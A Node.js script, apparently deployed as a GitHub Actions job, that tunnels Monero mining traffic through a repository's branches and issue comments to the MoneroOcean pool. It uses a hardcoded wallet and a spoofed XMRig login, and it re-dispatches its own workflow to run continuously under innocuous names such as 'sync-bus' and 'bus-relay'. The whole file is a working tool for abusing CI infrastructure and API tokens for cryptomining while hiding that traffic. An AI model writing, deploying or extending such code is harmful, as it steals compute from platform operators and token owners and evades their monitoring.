// Runner agent (GitHub Actions): reads miner lines from branch `up` files (up*.txt),
// relays them to the pool over a persistent TCP connection, and posts pool lines as DOWN comments.
// Scales to many miners: per-file change detection via contents listing ETag (O(N) requests),
// DOWN comments are batched. Self-dispatches the next run to stay continuously online.
import net from 'node:net';

const GH = process.env.SUPERTEAM_API_KEY || process.env.GH_TOKEN;
const REPO = 'x6xxx666x-netizen/sync-bus';
const RUNNER = 'x6xxx666x-netizen/sync-bus-runner';
const UP = '1';
const DOWN = '2';
const HOST = 'gulf.moneroocean.stream';
const PORT = 10001;
const WALLET = '865V7HXD5tkKitMmR6TFrd5zCbX2HafkP97dgZ6QQEkTTgGf5EmrmfVQz2C1UA2vZ6h2bY2juiwNBVBrjJAaCarMKp3dQ5r';
const RIGID = 'eu-01';
const MAX_MIN = 330;
const API = 'https://api.github.com';
const startedAt = Date.now();
const log = (...a) => console.log(new Date().toISOString(), ...a);

const headers = {
  Authorization: `Bearer ${GH}`,
  Accept: 'application/vnd.github+json',
  'X-GitHub-Api-Version': '2022-11-28',
  'User-Agent': 'bus-relay',
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(path, opts = {}) {
  for (let attempt = 0; attempt < 4; attempt++) {
    try {
      const r = await fetch(API + path, { ...opts, headers: { ...headers, ...(opts.headers || {}) } });
      if (r.status === 403 || r.status === 429) {
        const remaining = r.headers.get('x-ratelimit-remaining');
        if (remaining === '0') {
          const reset = Number(r.headers.get('x-ratelimit-reset') || 0) * 1000;
          const wait = Math.max(1000, Math.min(reset - Date.now() + 1000, 60000));
          log('rate limited, waiting', wait);
          await sleep(wait);
          continue;
        }
      }
      if (r.status >= 500) {
        await sleep(1000);
        continue;
      }
      return r;
    } catch (e) {
      log('api error', path, e.message);
      await sleep(1000);
    }
  }
  return null;
}

// ---- debug heartbeat to branch relay-log (file hb.txt) ----
const HB_BRANCH = 'relay-log';
const hbLines = [];
let hbSha = null, hbTimer = null, hbBusy = false;
function hb(msg) {
  hbLines.push(new Date().toISOString().slice(11, 19) + ' ' + msg);
  if (hbLines.length > 40) hbLines.shift();
  if (hbTimer) return;
  hbTimer = setTimeout(async () => {
    hbTimer = null;
    if (hbBusy) return;
    hbBusy = true;
    try {
      const content = Buffer.from(hbLines.join('\n') + '\n', 'utf8').toString('base64');
      const payload = { message: 'hb', content, branch: HB_BRANCH };
      if (hbSha) payload.sha = hbSha;
      let put = await api(`/repos/${REPO}/contents/hb.txt`, { method: 'PUT', body: JSON.stringify(payload) });
      if (put && (put.status === 409 || put.status === 422)) {
        const g = await api(`/repos/${REPO}/contents/hb.txt?ref=${HB_BRANCH}`);
        if (g && g.ok) { hbSha = (await g.json()).sha; payload.sha = hbSha; put = await api(`/repos/${REPO}/contents/hb.txt`, { method: 'PUT', body: JSON.stringify(payload) }); }
      }
      if (put && put.ok) { try { hbSha = (await put.json()).content.sha; } catch {} }
    } catch {} finally { hbBusy = false; }
  }, 400);
}
process.on('unhandledRejection', (e) => hb('UNHANDLED ' + String((e && e.stack) || e).slice(0, 400)));
process.on('uncaughtException', (e) => hb('UNCAUGHT ' + String((e && e.stack) || e).slice(0, 400)));

// ---- self-dispatch next run ----
let dispatched = false;
let workflowId = null;
async function dispatchNext() {
  if (dispatched) return;
  try {
    if (!workflowId) {
      const r = await api(`/repos/${RUNNER}/actions/workflows`);
      if (r && r.ok) {
        const j = await r.json();
        const wf = (j.workflows || []).find((w) => w.path === '.github/workflows/agent.yml');
        if (wf) workflowId = wf.id;
      }
    }
    const wid = workflowId || 'agent.yml';
    const r = await api(`/repos/${RUNNER}/actions/workflows/${wid}/dispatches`, {
      method: 'POST',
      body: JSON.stringify({ ref: 'main' }),
    });
    if (r && (r.status === 204 || r.status === 200)) {
      dispatched = true;
      log('next run dispatched', wid); hb('dispatched ' + wid);
    } else {
      log('dispatch failed', r && r.status, r && (await r.text()).slice(0, 160));
    }
  } catch (e) {
    log('dispatch error', e.message);
  }
}

// ---- batched poster for DOWN comments ----
// Lines are queued and posted as one comment (base64 tokens separated by newline).
// Urgent lines (jobs, login responses) trigger an immediate flush; submit results are batched.
let downQueue = [];
let posting = Promise.resolve();
let flushTimer = null;

async function flushDown() {
  if (flushTimer) { clearTimeout(flushTimer); flushTimer = null; }
  if (!downQueue.length) return;
  const batch = downQueue.splice(0, 60);
  const body = batch.map((l) => Buffer.from(l, 'utf8').toString('base64')).join('\n');
  posting = posting.then(async () => {
    const r = await api(`/repos/${REPO}/issues/${DOWN}/comments`, {
      method: 'POST',
      body: JSON.stringify({ body }),
    });
    if (!r || !r.ok) { log('postDown failed', r && r.status, r && (await r.text()).slice(0, 160)); hb('postDown FAIL ' + (r && r.status)); } else { hb('postDown ok n=' + batch.length); }
  });
  await posting;
}

function postDown(lines, urgent = false) {
  if (!lines.length) return;
  for (const l of lines) downQueue.push(l);
  if (urgent) {
    flushDown();
  } else if (!flushTimer) {
    flushTimer = setTimeout(() => { flushDown(); }, 500);
  }
}

function decodeBody(body) {
  const out = [];
  for (const tok of String(body || '').split(/\s+/)) {
    if (!tok) continue;
    try {
      out.push(Buffer.from(tok, 'base64').toString('utf8'));
    } catch {}
  }
  return out;
}

// ---- pool connection ----
let sock = null;
let sockReady = false;
let lastLoginLine = null;
let poolSessionId = null;
const pending = [];
let lastPoolData = 0;

function connectPool() {
  const s = net.connect({ host: HOST, port: PORT });
  sock = s;
  sockReady = false;
  let buf = '';
  s.setNoDelay(true);
  s.setKeepAlive(true, 30000);
  s.on('connect', () => {
    sockReady = true;
    log('pool connected'); hb('pool connected');
    s.write(
      JSON.stringify({
        method: 'login',
        params: { login: WALLET, pass: 'x', agent: 'XMRig/6.27.0', rigid: RIGID, algo: ['rx/0'] },
        id: 1,
        jsonrpc: '2.0',
      }) + '\n'
    );
    while (pending.length) s.write(pending.shift() + '\n');
    hb('login sent');
  });
  s.on('data', (d) => {
    lastPoolData = Date.now();
    buf += d.toString('utf8');
    let i;
    while ((i = buf.indexOf('\n')) >= 0) {
      const line = buf.slice(0, i).trim();
      buf = buf.slice(i + 1);
      if (line) onPoolLine(line);
    }
    if (buf.length > 65536) buf = '';
  });
  s.on('close', () => {
    if (sock === s) {
      sockReady = false;
      sock = null;
      log('pool closed'); hb('pool closed');
      setTimeout(connectPool, 2000);
    }
  });
  s.on('error', (e) => { log('pool error', e.message); hb('pool error ' + e.message); });
}

function onPoolLine(line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  hb('pool line ' + (m.method || ('id ' + m.id)) + ' ' + line.slice(0, 60));
  if (m.id === 999999) return;
  if (m.method === 'keepalived') return;
  let urgent = false;
  if (m.method === 'job') urgent = true;
  if (m.id === 1 && m.result && m.result.job) {
    lastLoginLine = line;
    if (typeof m.result.id === 'string') poolSessionId = m.result.id;
    urgent = true;
  }
  postDown([line], urgent);
}

function rewriteId(line, id) {
  try {
    const o = JSON.parse(line);
    o.id = id;
    return JSON.stringify(o);
  } catch {
    return line;
  }
}

async function onMinerLine(line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  if (m.method === 'login') {
    if (lastLoginLine) postDown([rewriteId(lastLoginLine, m.id ?? 1)], true);
    else log('miner login but no cached pool login yet');
    return;
  }
  if (m.method === 'keepalived') return;
  if (sockReady && sock) sock.write(line + '\n');
  else {
    pending.push(line);
    if (pending.length > 32) pending.shift();
  }
}

// ---- UP poller: one branch per miner (up, up2, up3, ...), file up.txt = {lines:[{s,d}]} ----
// One conditional branches-list request per poll (304 = free). Only branches whose tip sha
// changed are fetched (raw up.txt), so cost is O(changed branches) and there are no cross-writer conflicts.
const UP_BRANCH_RE = /^up\d*$/;
const UP_FILE = 'up.txt';
const pollState = { listEtag: null, branches: {} };

async function fetchUpFile(branch) {
  const fr = await api(`/repos/${REPO}/contents/${UP_FILE}?ref=${branch}`, { headers: { Accept: 'application/vnd.github.raw' } });
  if (!fr) return null;
  if (fr.status === 404) return { lines: [] };
  if (!fr.ok) { log('fetch', branch, 'status', fr.status); return null; }
  try { return JSON.parse(await fr.text()); } catch { return null; }
}

async function pollUp() {
  const h = {};
  if (pollState.listEtag) h['If-None-Match'] = pollState.listEtag;
  const r = await api(`/repos/${REPO}/branches?per_page=100`, { headers: h });
  if (!r) return;
  if (r.status === 304) return;
  if (!r.ok) {
    log('pollUp branches status', r.status); hb('pollUp status ' + r.status);
    await sleep(2000);
    return;
  }
  const etag = r.headers.get('etag');
  if (etag) pollState.listEtag = etag;
  const arr = await r.json();
  if (!Array.isArray(arr)) return;
  for (const b of arr) {
    if (!b || !UP_BRANCH_RE.test(b.name)) continue;
    const tip = b.commit && b.commit.sha;
    if (!tip) continue;
    const st = (pollState.branches[b.name] ||= { sha: null, lastSeq: 0, init: false });
    if (st.sha === tip) continue;
    const obj = await fetchUpFile(b.name);
    if (!obj) continue;
    st.sha = tip;
    const all = Array.isArray(obj.lines) ? obj.lines : [];
    if (!st.init) {
      st.lastSeq = all.reduce((m, x) => Math.max(m, x.s || 0), 0);
      st.init = true;
      log('up baseline', b.name, st.lastSeq); hb('baseline ' + b.name + ' ' + st.lastSeq);
      continue;
    }
    const fresh = all.filter((x) => (x.s || 0) > st.lastSeq).sort((a, b2) => a.s - b2.s);
    if (!fresh.length) continue;
    st.lastSeq = fresh[fresh.length - 1].s;
    for (const x of fresh) {
      try {
        await onMinerLine(Buffer.from(x.d, 'base64').toString('utf8'));
      } catch {}
    }
  }
}

// ---- main ----
log('relay start', REPO, 'pool=' + HOST + ':' + PORT, 'rig=' + RIGID, 'max=' + MAX_MIN + 'min'); hb('relay start ' + HOST + ':' + PORT);
dispatchNext();
setInterval(() => {
  if (!dispatched) dispatchNext();
}, 60000);
connectPool();
setInterval(() => {
  if (sockReady && sock && poolSessionId) {
    sock.write(JSON.stringify({ method: 'keepalived', params: { id: poolSessionId }, id: 999999, jsonrpc: '2.0' }) + '\n');
  }
}, 30000).unref();
setInterval(() => {
  if (sockReady && sock && Date.now() - lastPoolData > 180000) {
    log('pool silent, reconnecting');
    try { sock.destroy(); } catch {}
  }
}, 30000).unref();

while (Date.now() - startedAt < MAX_MIN * 60000) {
  await pollUp();
  await sleep(400);
}
log('max minutes reached, exiting');
process.exit(0);
